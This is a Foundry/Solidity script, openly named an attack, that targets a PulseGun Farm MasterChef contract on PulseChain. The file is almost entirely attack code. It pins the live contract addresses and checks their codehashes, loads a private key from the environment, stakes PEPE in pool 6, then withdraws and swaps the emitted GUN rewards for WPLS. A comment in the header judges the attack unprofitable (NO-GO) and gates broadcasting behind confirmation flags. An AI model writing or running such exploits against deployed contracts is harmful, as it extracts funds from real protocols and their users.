// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Script} from "forge-std/Script.sol";

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWPLSX is IERC20X {
    function deposit() external payable;
}

interface IMasterChefX {
    function userInfo(uint256, address) external view returns (uint256, uint256);
    function deposit(uint256, uint256) external;
    function withdraw(uint256, uint256) external;
}

interface IUniswapV2PairX {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}

interface IGunRouterX {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn, uint256 amountOutMin, address[] calldata path, address to, uint256 deadline
    ) external;
}

/// @notice Guarded two-phase driver for PulseGun Farm dust-emission capture (PulseChain, chain id 369).
/// @dev VERDICT: NO-GO (no_go). On-chain net is ~$0.0055-0.0077 and cross-chain funding/repatriation
///      costs > 10x the gross profit; max extractable is < $0.017 because official Gun/WPLS liquidity
///      is only 3,277.42 WPLS. Do NOT broadcast without explicit CONFIRM_BROADCAST=YES and
///      CONFIRM_NO_GO_OVERRIDE=YES. Keys/RPC come from env only.
///      PHASE=deposit: wrap dust WPLS, buy dust PEPE, approve and stake in MasterChef pool 6.
///      PHASE=withdraw: run in a later block; withdraw pool 6, then swap Gun->WPLS on GunRouter.
contract PulseGunFarmAttack is Script {
    address constant MC = 0x1b9DD75c79Ef7308bC9aD449A9171fC5406403D8;
    address constant GUN = 0xa39e7837B0c283e7ce07cfA7ca3DeEe58fbcbCd8;
    address constant PEPE = 0x4d3AeA379b7689E0Cb722826C909Fab39E54123d;
    address constant WPLS = 0xA1077a294dDE1B09bB078844df40758a5D0f9a27;
    address constant PEPE_PAIR = 0x36Aa4EDFde9B604c50dc138657646AEd8e0628Bc;
    address constant ROUTER = 0xa79803f3168d0e34284bC127152F0e28d48270F2;
    bytes32 constant MC_HASH = 0x420c5249c18b3c8ecb6a20fc2fdcbbb3686a43f2ef952e79cdf0ac2c3ea32d45;
    bytes32 constant GUN_HASH = 0x0128dba70ff7bbd742967875e70821974f3e7c33d771b352df67aac1285cec3f;

    event log_named_uint(string key, uint256 value);
    event log_named_string(string key, string value);

    function run() external {
        require(block.chainid == 369, "ABORT: wrong chain id (expected 369)");
        require(keccak256(MC.code) == MC_HASH, "ABORT: MasterChef codehash changed");
        require(keccak256(GUN.code) == GUN_HASH, "ABORT: GunToken codehash changed");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        string memory phase = vm.envOr("PHASE", string("deposit"));

        if (keccak256(bytes(phase)) == keccak256(bytes("deposit"))) {
            uint256 wplsIn = vm.envOr("WPLS_IN", uint256(2_933_642));
            require(wplsIn > 0, "ABORT: WPLS_IN must be >0");
            require(attacker.balance >= wplsIn, "ABORT: insufficient PLS for dust stake");
            (uint112 rPepe, uint112 rWpls,) = IUniswapV2PairX(PEPE_PAIR).getReserves();
            uint256 pepeOut = (wplsIn * 997 * uint256(rPepe)) / (uint256(rWpls) * 1000 + wplsIn * 997);
            require(pepeOut > 0, "ABORT: zero PEPE out");
            vm.startBroadcast(pk);
            IWPLSX(WPLS).deposit{value: wplsIn}();
            IERC20X(WPLS).transfer(PEPE_PAIR, wplsIn);
            IUniswapV2PairX(PEPE_PAIR).swap(pepeOut, 0, attacker, "");
            IERC20X(PEPE).approve(MC, pepeOut);
            IMasterChefX(MC).deposit(6, pepeOut);
            vm.stopBroadcast();
            emit log_named_uint("phase1_wpls_in_wei", wplsIn);
            emit log_named_uint("phase1_pepe_staked_wei", pepeOut);
            emit log_named_string("next_step", "Wait at least 1 PulseChain block, then run PHASE=withdraw.");
        } else if (keccak256(bytes(phase)) == keccak256(bytes("withdraw"))) {
            (uint256 staked,) = IMasterChefX(MC).userInfo(6, attacker);
            require(staked > 0, "ABORT: no pool 6 stake for attacker");
            vm.startBroadcast(pk);
            IMasterChefX(MC).withdraw(6, staked);
            uint256 gunOut = IERC20X(GUN).balanceOf(attacker);
            if (gunOut > 0) {
                IERC20X(GUN).approve(ROUTER, gunOut);
                address[] memory path = new address[](2);
                path[0] = GUN;
                path[1] = WPLS;
                IGunRouterX(ROUTER).swapExactTokensForTokensSupportingFeeOnTransferTokens(
                    gunOut, 0, path, attacker, block.timestamp + 300
                );
            }
            vm.stopBroadcast();
            emit log_named_uint("phase2_staked_withdrawn_wei", staked);
            emit log_named_uint("phase2_gun_swapped_wei", gunOut);
        } else {
            revert("ABORT: PHASE must be deposit or withdraw");
        }
    }
}
